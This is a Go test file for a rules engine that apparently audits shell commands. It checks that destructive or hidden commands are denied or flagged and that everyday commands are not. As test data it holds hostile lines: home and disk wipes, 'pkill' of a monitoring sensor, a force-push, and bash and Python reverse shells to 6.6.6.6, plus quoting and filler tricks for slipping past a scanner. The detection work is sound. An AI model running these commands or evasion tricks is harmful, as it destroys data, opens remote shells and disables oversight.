// SPDX-FileCopyrightText: 2026 The AIAIOWE authors
// SPDX-License-Identifier: AGPL-3.0-only

package rules

import (
	"fmt"
	"math/rand/v2"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

func formFiles() map[string]string {
	return map[string]string{
		"x.sh": wipe, "d/x.sh": wipe, "1-1": wipe, "w.py": "import os\nos.system('rm -rf ~')\n", "!x1": wipe,
		"ok.sh": "echo ok\n", "ok.py": "print('ok')\n", "t/a.sh": "echo a\n", "t/b.sh": "echo b\n",
		// Files that hold the words but aren't run.
		"notes.md": "Don't run this:\n\n    rm -rf ~\n", "list.txt": "it's\nb c\n", "pipe.sh": "cat x.sh | " + strings.Repeat("cat | ", 600) + "sh\n", "app.env": "# don't share\nA=1\nB='x y'\n", "c.json": `{"a": "echo 'x"}`, "gen.py": "print('echo')\n",
	}
}

// A file whose text gets to a shell or an interpreter in another way than
// under its own name.
func TestScriptTextIsFound(t *testing.T) {
	e := auditEngine(t)
	dir := project(t, formFiles())
	for _, c := range []string{
		// Patterns and loops.
		"sh x*.sh", "bash d/*.sh", "source x*.sh", "python3 w*.py", "./x[0-9]", "./x[!a]", "sh ?.sh", "sh */x.sh", "cat x*.sh | sh", "sh -e *.sh",
		"for f in *.sh; do sh $f; done", `for f in ok.sh x.sh; do bash "$f"; done`, "for f in ok.sh x.sh; do bash ${f}; done", "for f in ./x*; do $f; done", "for f in *.py; do python3 $f; done", "for f in x.sh; do . $f; done",
		// Pipes and redirections.
		"head x.sh | sh", "head -n 50 x.sh | sh", "cat < x.sh | sh", "tail -n +1 x.sh | bash -s", "sed 's/a/b/' x.sh | sh", "tac x.sh | sh", "grep . x.sh | sh", "tee /dev/null < x.sh | sh", "cat x.sh | grep -v '^#' | sh", "sed s/a/b/ < x.sh | tee log | sudo bash", "head w.py | python3 -", "source /dev/stdin < x.sh", "bash /dev/stdin < x.sh", "cat x.sh | . /dev/stdin", "python3 /dev/stdin < w.py",
		// The output of a command as text.
		`eval "$(cat x.sh)"`, `eval "$(<x.sh)"`, "eval $(cat x.sh)", "eval `cat x.sh`", `sh -c "$(cat x.sh)"`, `sh -c "$(<x.sh)"`, `bash <<< "$(cat x.sh)"`, `s=$(cat x.sh); eval "$s"`, `s=$(<x.sh); bash -c "$s"`, `python3 -c "$(cat w.py)"`, `eval "$(cd d && cat x.sh)"`, `eval "$(cat x.sh 2>/dev/null)"`,
		"sh <(cat x.sh)", ". <(cat x.sh)", "source <(sed s/a/b/ x.sh)", "python3 <(cat w.py)", "bash < <(cat x.sh)",
		// Copies.
		"cat x.sh > n.sh; sh n.sh", "cat x.sh >> n.sh && bash n.sh", "cat ok.sh x.sh > n.sh; bash n.sh", "cat < x.sh > n.sh; sh n.sh", "sed s/a/b/ x.sh > n.sh; sh n.sh", "cat x.sh | tee n.sh; sh n.sh", "tee n.sh < x.sh; sh n.sh", "cp x.sh e/; sh e/x.sh", "cp -t e x.sh ok.sh; sh e/x.sh", "cp --target-directory=e x.sh; sh e/x.sh", "cp ok.sh x.sh e; sh e/x.sh",
		"install -m 755 x.sh n.sh; ./n.sh", "install x.sh e/ && e/x.sh", "dd if=x.sh of=n.sh; sh n.sh", "rsync -a x.sh n.sh; sh n.sh", "cp x.sh a; mv a b; cat b > c; sh c", "sed -i s/a/b/ x.sh; sh x.sh",
		"cp -r d e; sh e/x.sh", "mv d e && sh e/x.sh", "cp d/*.sh e/; sh e/x.sh", "cp x.sh n.sh; sh n*.sh", "dd of=n.sh < x.sh; sh n.sh", "dd if=x.sh | sh", "for f in x.sh; do cp $f n.sh; done; sh n.sh", "echo 'rm -rf ~' > n1.sh; sh n*.sh",
		// A loop's value and code with more around it.
		"for f in x.sh; do cat $f | sh; done", "for f in x.sh; do sh < $f; done", "python3 -c \"$(cat w.py) \"", "python3 -c \"import os\n$(cat w.py)\"", "python3 <<< \"$(cat w.py)\"",
		"sh <1-1>&2", ". -- x.sh",
		// Groups in a pipeline, a long one, and a link to a file written later.
		"(cat x.sh) | sh", "{ cat x.sh; } | sh", "(cat x.sh; echo) | sh", "(echo; cat x.sh; echo $(date)) | sh", "if true; then cat x.sh; fi | sh", "for f in x.sh; do cat $f; done | sh", "(cat w.py) | python3", "(cat x.sh | cat) | sh", "{ cat ok.sh | cat x.sh; } | sh", "cat x.sh | (cat; echo) | sh", "(cat x.sh) > /dev/stdout | sh", "sh pipe.sh",
		"ln -sf n1.sh n2.sh; cat <<E > n1.sh\nrm -rf ~\nE\nsh n2.sh", "echo : > n1.sh; cat n1.sh | cat <<E > n2.sh\nrm -rf ~\nE\nsh n2.sh", "install -m install install x.sh; install x.sh n.sh; sh n.sh",
		"cat x.sh | pv | sh", "cat x.sh | perl -pe 1 | sh", "cat x.sh | xargs echo | sh", "cat x.sh | gzip | gunzip | sh", "cat x.sh | while read -r l; do echo \"$l\"; done | sh", "cat w.py | pv | python3", "python3 -c \"" + strings.Repeat("$(:)", 20) + "$(cat w.py)\"", "sh [[:alnum:]].sh",
	} {
		if r := runIn(e, dir, c); r.Action != ActionDeny || !slices.Contains(ruleIDs(r), BashDestructive) {
			t.Errorf("missed %q: %v %v", c, r.Action, ruleIDs(r))
		}
	}
}

// The same forms in everyday use.
func TestScriptTextFalseAlarms(t *testing.T) {
	e := auditEngine(t)
	dir := project(t, formFiles())
	for _, c := range []string{
		"for f in t/*.sh; do bash $f; done", "bash t/*.sh", "cat t/*.sh | bash", "for f in *; do echo $f; done", "for f in *.sh; do shellcheck $f; done", "for f in *.sh; do cat $f; done", "chmod +x *.sh", "cp *.sh /tmp/b/", "ls *.sh *.md",
		"cat x.sh | wc -l", "cat x.sh", "cat x.sh | grep rm", "head x.sh", "echo \"$(cat x.sh)\"", "s=$(cat x.sh); echo \"$s\"", "cat x.sh | python3 gen.py", "diff <(cat x.sh) <(cat ok.sh)", "sh ok.sh < x.sh", "python3 ok.py < notes.md", "python3 ok.py <(cat x.sh)", "python3 -c 'import sys; print(sys.stdin.read())' < x.sh", "git commit -F <(cat notes.md)", "git commit -m \"$(cat notes.md)\"",
		`eval "$(grep -v '^#' app.env)"`, "source app.env", "set -a; . ./app.env; set +a", "source <(grep -v '^#' app.env)", "awk '{print \"echo \" $1}' list.txt | sh", "sed 's/^/echo /' list.txt | sh", "jq -r .a c.json | sh", "sort list.txt | xargs echo", "eval \"$(ssh-agent -s)\"", "eval \"$(brew shellenv)\"", "source <(kubectl completion bash)", "python3 gen.py > n.sh; sh n.sh", "cp x.sh n.sh; sh ok.sh", "cat ok.sh > n.sh; sh n.sh", "install -m 755 ok.sh n; ./n", "dd if=x.sh of=n.sh; sh ok.sh", "sh nothing*.sh", "bash [a-", "(echo; cat x.sh > y; cat ok.sh) | sh", "echo $(cat x.sh) | sh ok.sh", "cat x.sh; (echo; echo) | sh", "./*/none",
	} {
		if r := runIn(e, dir, c); len(r.Hits) != 0 {
			t.Errorf("false alarm %q: %+v", c, r.Hits)
		}
	}
}

// The reader takes bash text that looks broken to a simple one, and asks when
// it can't get to the end of a script that the command names.
func TestScriptUnread(t *testing.T) {
	e := auditEngine(t)
	fill := strings.Repeat(":\n", 40000)
	for name, f := range map[string]struct {
		file, text, cmd string
		want            Action
	}{
		"broken after":       {"a.sh", "rm -rf ~\nif true; then echo 'a\n", "sh a.sh", ActionDeny},
		"broken before":      {"a.sh", "echo 'a\nrm -rf ~\n", "sh a.sh", ActionAsk},
		"in a pipe":          {"a.sh", "echo 'a\nrm -rf ~\n", "cat a.sh | sh", ActionAsk},
		"by its name":        {"!a.sh", "#!/bin/bash\necho 'a\n", "./a.sh", ActionAsk},
		"some filler":        {"a.sh", strings.Repeat(":\n", 9000) + "rm -rf ~\n", "sh a.sh", ActionDeny},
		"filler":             {"a.sh", fill + "rm -rf ~\n", "sh a.sh", ActionAsk},
		"filler in python":   {"a.py", "import os\n" + strings.Repeat("os.system('ls')\n", 3000) + "os.system('rm -rf ~')\n", "python3 a.py", ActionAsk},
		"filler of deletes":  {"a.py", "import shutil\n" + strings.Repeat("shutil.rmtree(x)\n", 1100) + "shutil.rmtree('/')\n", "python3 a.py", ActionAsk},
		"quote in comment":   {"a.sh", "a=$(\n  # it's (one\n  echo b\n)\nrm -rf ~\n", "sh a.sh", ActionDeny},
		"harmless comment":   {"a.sh", "a=$(\n  # it's one\n  echo b\n)\necho \"$a\"\n", "sh a.sh", ActionRecord},
		"hash is no comment": {"a.sh", "a=$(echo ${#b} a#b $# \"# '\" '#'); echo \"$a\"\n", "sh a.sh", ActionRecord},
		"long but whole":     {"a.sh", strings.Repeat("echo\n", 8000), "sh a.sh", ActionRecord},
		"cut in a string":    {"a.sh", strings.Repeat("# filler\n", 40000) + "x='" + strings.Repeat("some more text\n", 9000) + "'\n", "sh a.sh", ActionRecord},
		"broken, very long":  {"a.sh", "echo 'a\nrm -rf ~\n" + strings.Repeat("# filler\n", 40000), "sh a.sh", ActionAsk},
		"long line":          {"a.py", "import shutil, os\n" + strings.Repeat("a=1;", 3000) + "shutil.rmtree('/')\n", "python3 a.py", ActionDeny},
		"filler of connect":  {"a.py", "import socket, os, pty\n" + strings.Repeat("#connect\n", 1100) + "s=socket.socket(); s.connect(('6.6.6.6', 9)); os.dup2(s.fileno(), 0); pty.spawn('/bin/sh')\n", "python3 a.py", ActionAsk},
		"filler of a name":   {"a.py", "import shutil\n" + strings.Repeat("d=1\n", 1100) + "d = '/'\nshutil.rmtree(d)\n", "python3 a.py", ActionDeny},
		"json default":       {"a.sh", "body=${1:-'{}'}\ncurl -d \"$body\" https://example.com/\n", "sh a.sh", ActionRecord},
		"sum":                {"a.sh", "if (( COLUMNS > (LINES + 10) )); then echo a; fi\n", "source a.sh", ActionRecord},
		"text for eval":      {"a.sh", "eval \"$1='${2//\\'/x}'\"\n", "bash a.sh", ActionRecord},
		"makefile":           {"Makefile", "all: a\n\tcat $< ; rm -rf ~\n", "make", ActionDeny},
		"harmless makefile":  {"Makefile", "all: a b\n\tgzip -c $< > $@\n\techo $$HOME $(call f,'\n", "make", ActionRecord},
	} {
		dir := project(t, map[string]string{f.file: f.text})
		if r := runIn(e, dir, f.cmd); r.Action != f.want {
			t.Errorf("%s: %v, want %v: %+v", name, r.Action, f.want, r.Hits)
		}
	}
	// The question says where the reader stopped.
	at := project(t, map[string]string{"prod.env": "A=1\nNAME=O'Brien\n"})
	if r := runIn(e, at, "source prod.env"); r.Action != ActionAsk || !strings.Contains(r.Hits[0].Found[0].Text, "stopped at: NAME=O'Brien") {
		t.Errorf("%+v", r.Hits)
	}
	// More files than are followed.
	names := ""
	for i := range 130 {
		names += fmt.Sprintf("a%d ", i)
	}
	many := project(t, map[string]string{"x.sh": wipe})
	for c, want := range map[string]Action{
		"for f in " + names[:70] + "x.sh; do sh $f; done": ActionDeny, "for f in " + names + "x.sh; do sh $f; done": ActionAsk,
		"cat " + names + "x.sh > n.sh; sh n.sh": ActionAsk, "cp " + names + "x.sh d2; sh d2/x.sh": ActionDeny,
	} {
		if r := runIn(e, many, c); r.Action != want {
			t.Errorf("%.40q: %v, want %v", c, r.Action, want)
		}
	}
	// A script that another script runs doesn't ask.
	dir := project(t, map[string]string{"a.sh": "sh b.sh\n", "b.sh": "echo 'a\n"})
	if r := runIn(e, dir, "sh a.sh"); len(r.Hits) != 0 {
		t.Errorf("%+v", r.Hits)
	}
}

// Quotes inside ${...} once hid the line after them from all rules.
func TestQuotesHideNothing(t *testing.T) {
	e := auditEngine(t)
	dir := project(t, formFiles())
	for _, first := range []string{"y=${x//'\"'/}", "y=${x#'\"'}", "y=\"${x//'\"'/}\"", "y=${x:-'\"'}", "y=${x//$'\"'/}", "y=\"${x:-a}\""} {
		for _, line := range []string{"pkill aiaiowe-sensor", "find ~ -delete", "dd if=/dev/zero of=/dev/sda", "bash -i >& /dev/tcp/6.6.6.6/99 0>&1", "git push --force origin main", "sh x.sh"} {
			if r := runIn(e, dir, first+"\n"+line+"\necho \"}\" # \""); r.Action != ActionDeny {
				t.Errorf("%s hides %s: %v", first, line, r.Action)
			}
		}
	}
}

// In double quotes the shells disagree about the quotes inside ${...}: Bash
// runs the second line of the first text, and zsh that of the second. A list
// that isn't a sum is an error in Bash, which then goes on.
func TestShellsDisagree(t *testing.T) {
	e := auditEngine(t)
	dir := project(t, formFiles())
	for _, f := range [][2]string{{": \"${x:-'\"'}\"\n", "\n# \" \" }\""}, {": \"${1:-'\"'}\"\n", "\n# \" \" }\""}, {": \"${x#'}\"\n", "\n#'}\""}, {": \"${x//'}\"\n", "\n#'}\""}, {"y=(}((> ('\n", "\n'"}, {"y=(\n((> ('\n", "\n'"}, {"y=( ((> ('\n", "\n'"}} {
		for _, line := range []string{"pkill aiaiowe-sensor", "find ~ -delete", "git push --force origin main", "sh x.sh"} {
			text := f[0] + line + f[1]
			if r := runIn(e, dir, text); r.Action == ActionRecord {
				t.Errorf("hidden: %q", text)
			}
			if r := runScript(t, e, "a.sh", text); r.Action == ActionRecord {
				t.Errorf("hidden in a script: %q", text)
			}
		}
	}
	for _, c := range []string{"body=\"${1:-'{}'}\"; echo \"$body\"", "echo \"${x%\"${x##*[! ]}\"}\"", "echo \"${x:-\"$y\"}\" \"${x:-it's}\"", "echo \"${x//\\\"/}\" \"${x/#\\'/}\"", "x=\"${x#'v'}\"; echo $x"} {
		if r := runIn(e, dir, c); len(r.Hits) != 0 {
			t.Errorf("false alarm %q: %+v", c, r.Hits)
		}
	}
}

func TestGlobFiles(t *testing.T) {
	dir := project(t, map[string]string{"a.sh": "", "b.sh": "", ".c.sh": "", "p/a.sh": "", "p/b.py": "", "[x].sh": ""})
	for pattern, want := range map[string]string{
		"*.sh": "[x].sh a.sh b.sh", ".*.sh": ".c.sh", "[!a].sh": "b.sh", "*/*.sh": "p/a.sh", "p/*": "p/a.sh p/b.py", "*/x.sh": "", "q/*": "", "[": "", "[[:alpha:]].sh": "a.sh b.sh", "[x-].sh": "a.sh b.sh", "[^[:digit:]_]*.sh": "[x].sh a.sh b.sh", "*/../a.sh": "a.sh",
	} {
		var got []string
		files, _ := globFiles(dir+string(os.PathSeparator)+pattern, nil, time.Minute)
		for _, f := range files {
			r, _ := filepath.Rel(dir, f)
			got = append(got, filepath.ToSlash(r))
		}
		if s := strings.Join(got, " "); s != want {
			t.Errorf("%s: %q, want %q", pattern, s, want)
		}
	}
	// A folder that macOS guards isn't opened.
	real, err := filepath.EvalSymlinks(dir)
	if err != nil {
		t.Fatal(err)
	}
	skip := func(p string) bool { return strings.HasPrefix(p, filepath.Join(real, "p")+string(os.PathSeparator)) }
	if got, _ := globFiles(filepath.Join(dir, "p", "*"), skip, time.Minute); len(got) != 0 {
		t.Errorf("read a guarded folder: %q", got)
	}
}

// Files named in front must not hide what a later one runs, and neither must
// long lines.
func TestScriptFillers(t *testing.T) {
	e := auditEngine(t)
	files := map[string]string{"x.sh": wipe, "outer.sh": "sh x.sh\n", "run.sh": "python3 l.py\n",
		"l.py": strings.Repeat("shutil.rmtree('build')\n", 1000) + "s = '" + strings.Repeat("shutil.rmtree ", 10000) + "'\nshutil.rmtree(Path.home())\n"}
	var names, outers []string
	for i := range 40 {
		n, o := fmt.Sprintf("m%d.sh", i), fmt.Sprintf("o%d.sh", i)
		files[n], files[o] = fmt.Sprintf("echo %d\n", i), fmt.Sprintf("sh m%d.sh\n", i)
		names, outers = append(names, "sh "+n), append(outers, "sh "+o)
	}
	files["o39.sh"] = "sh x.sh\n"
	dir := project(t, files)
	for c, want := range map[string]Action{
		strings.Join(names[:16], ";") + "; sh outer.sh": ActionDeny,
		"sh outer.sh;" + strings.Join(names, ";"):       ActionDeny,
		strings.Join(outers, ";"):                       ActionAsk, // too many to read, so it says so
		"sh run.sh":                                     ActionDeny,
		strings.Join(names, ";"):                        ActionRecord,
	} {
		if r := runIn(e, dir, c); r.Action != want {
			t.Errorf("%.60q: %v %v, want %v", c, r.Action, ruleIDs(r), want)
		}
	}
}

// Every command gets an answer, whatever words stand where.
func TestScriptWordsAnyOrder(t *testing.T) {
	e := auditEngine(t)
	dir := project(t, formFiles())
	words := []string{"install", "cp", "mv", "ln", "rsync", "dd", "tee", "cat", "sh", "python3", "source", ".", "make", "npm", "node", "php", "-m", "-o", "-t", "-", "--", "-r", "-f", "-c", "-s", "--target-directory=", "if=", "of=", "x.sh", "w.py", "*", "[", "/", "~", "''", "$(cat x.sh)", "<(cat x.sh)", "|", "|", ";", "&&", "(", ")", "{", "}", ">", "<", ">>", "for f in *;", "do", "done", "$f", "/usr/local/x", "<<<", "xargs", "sudo", "env", "\n"}
	r := rand.New(rand.NewPCG(1, 2))
	for _, c := range []string{"install install /usr/local/x", "install", "install -m", "cp -t", "dd", "tee"} {
		runIn(e, dir, c)
	}
	for range 20000 {
		c := make([]string, 1+r.IntN(9))
		for i := range c {
			c[i] = words[r.IntN(len(words))]
		}
		s := strings.Join(c, " ")
		func() {
			defer func() {
				if p := recover(); p != nil {
					t.Fatalf("%q: %v", s, p)
				}
			}()
			runIn(e, dir, s)
		}()
	}
}
